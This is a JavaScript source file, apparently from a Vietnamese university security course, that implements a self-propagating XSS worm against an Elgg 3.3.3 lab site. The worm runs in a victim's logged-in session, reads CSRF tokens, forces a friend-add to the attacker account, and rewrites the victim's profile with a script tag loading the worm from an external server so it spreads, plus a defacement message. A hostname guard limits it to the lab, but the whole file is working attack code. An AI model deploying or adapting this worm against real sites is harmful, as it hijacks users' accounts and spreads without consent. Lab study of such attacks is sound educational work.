/*
 * worm.js — Self-Propagation XSS worm cho lab Elgg 3.3.3 (baseline :8081)
 * Đề tài 06. XSS — Nhóm 6, An toàn máy tính (CompSec K68A4)
 *
 * PHẠM VI: chỉ chạy trong lab cục bộ của dự án này. File được phục vụ từ
 *          http://127.0.0.1:8000/worm.js và chỉ được nhúng bằng một thẻ
 *          <script src="..."> nằm trong trường Brief Description.
 *
 * CƠ CHẾ (đúng yêu cầu bài tập):
 *   1. Brief Description bị giới hạn 250 ký tự nên chỉ chứa 1 thẻ script
 *      trỏ tới file này (payload ~55 ký tự) — "Payload Length Restriction Bypass".
 *   2. Khi nạn nhân mở hồ sơ có payload, trình duyệt nạn nhân tải file này
 *      từ web server bên ngoài và thực thi trong origin Elgg + phiên đăng nhập.
 *   3. Worm làm 3 việc dưới phiên nạn nhân:
 *        (a) Tự kết bạn với tài khoản tấn công (mặc định student_one, GUID 56)
 *        (b) Ghi lại đúng payload ban đầu vào Brief Description của nạn nhân
 *            -> hồ sơ nạn nhân trở thành điểm phát tán mới (tự lan truyền)
 *        (c) Đổi About me thành "Tài khoản này đã bị Hack bởi <MSV>"
 *
 * GUARD AN TOÀN: nếu file bị đưa ra khỏi lab (hostname khác elgg-lab.test),
 * worm dừng ngay, không đọc token, không gửi request.
 */

(function () {
  "use strict";

  // ====== THÔNG SỐ CỦA LAB (một nguồn sự thật cho cả worm và bộ tool) ======
  var LAB_HOST = "elgg-lab.test";                       // hostname của baseline
  var ATTACKER_GUID = 56;                               // student_one
  var MSV = "23001913";                                 // mã sinh viên nhóm
  var WORM_URL = "http://127.0.0.1:8000/worm.js";       // web server bên ngoài

  // Payload lưu trong Brief Description: 55 ký tự, an toàn dưới giới hạn 250.
  var PAYLOAD = '<script src="' + WORM_URL + '"><\/script>';
  var HACK_MSG = "Tài khoản này đã bị Hack bởi " + MSV;

  // ====== GUARD: chỉ chạy trong lab ======
  if (window.location.hostname !== LAB_HOST || window.location.protocol !== "http:") {
    return;
  }

  // Mỗi trang chỉ cho phép worm chạy 1 lần: tránh 2 POST đua nhau khi payload
  // xuất hiện nhiều lần trong cùng một trang (ví dụ trang /members).
  if (window.__wormRan) {
    return;
  }
  window.__wormRan = true;
  window.__wormLab = { status: "waiting" };

  // URL gốc của Elgg, dùng để gọi action cùng origin (kèm cookie phiên).
  function siteUrl() {
    var wwwroot = (typeof elgg !== "undefined" && elgg.config && elgg.config.wwwroot) ? elgg.config.wwwroot : "";
    if (typeof wwwroot === "string" && wwwroot !== "") {
      return wwwroot.charAt(wwwroot.length - 1) === "/" ? wwwroot : wwwroot + "/";
    }
    return window.location.origin + "/";
  }

  // Elgg 3.3 chưa chắc đã nạp xong khi script này chạy: elgg.js nằm cuối trang.
  function ready() {
    return typeof elgg !== "undefined" &&
      elgg.session && elgg.session.user &&
      elgg.security && elgg.security.token &&
      elgg.security.token.__elgg_ts && elgg.security.token.__elgg_token;
  }

  function attack() {
    var user = elgg.session.user;
    var sec = elgg.security.token;
    if (!user || !user.guid) {
      return false;
    }

    // Không tự tấn công tài khoản tấn công.
    if (Number(user.guid) === ATTACKER_GUID) {
      window.__wormLab.status = "attacker-skip";
      return true;
    }

    var site = siteUrl();
    var ts = encodeURIComponent(sec.__elgg_ts);
    var token = encodeURIComponent(sec.__elgg_token);
    var guid = encodeURIComponent(user.guid);

    // ==== (a) KẾT BẠN NGOÀI Ý MUỐN ====
    // GET /action/friends/add?friend=<attacker>&__elgg_ts=..&__elgg_token=..
    // Dùng Image để không quan tâm response/redirect.
    new Image().src = site + "action/friends/add?friend=" + ATTACKER_GUID +
      "&__elgg_ts=" + ts + "&__elgg_token=" + token;

    // ==== (b) + (c) SỬA HỒ SƠ NẠN NHÂN ====
    // briefdescription = PAYLOAD  -> điểm lan truyền mới
    // description      = HACK_MSG -> About me, bằng chứng kết quả
    var body =
      "briefdescription=" + encodeURIComponent(PAYLOAD) +
      "&accesslevel%5Bbriefdescription%5D=2" +
      "&description=" + encodeURIComponent(HACK_MSG) +
      "&accesslevel%5Bdescription%5D=2" +
      "&guid=" + guid +
      "&__elgg_ts=" + ts +
      "&__elgg_token=" + token;

    var xhr = new XMLHttpRequest();
    xhr.open("POST", site + "action/profile/edit", true);
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
    xhr.onload = function () {
      window.__wormLab.status = "done:" + xhr.status;
    };
    xhr.onerror = function () {
      window.__wormLab.status = "error";
    };
    xhr.send(body);
    return true;
  }

  window.__wormLab.status = "polling";

  if (ready()) {
    attack();
    return;
  }

  var startedAt = Date.now();
  var timer = setInterval(function () {
    if (ready()) {
      clearInterval(timer);
      attack();
    } else if (Date.now() - startedAt > 10000) {
      clearInterval(timer);
      window.__wormLab.status = "timeout";
    }
  }, 50);
})();
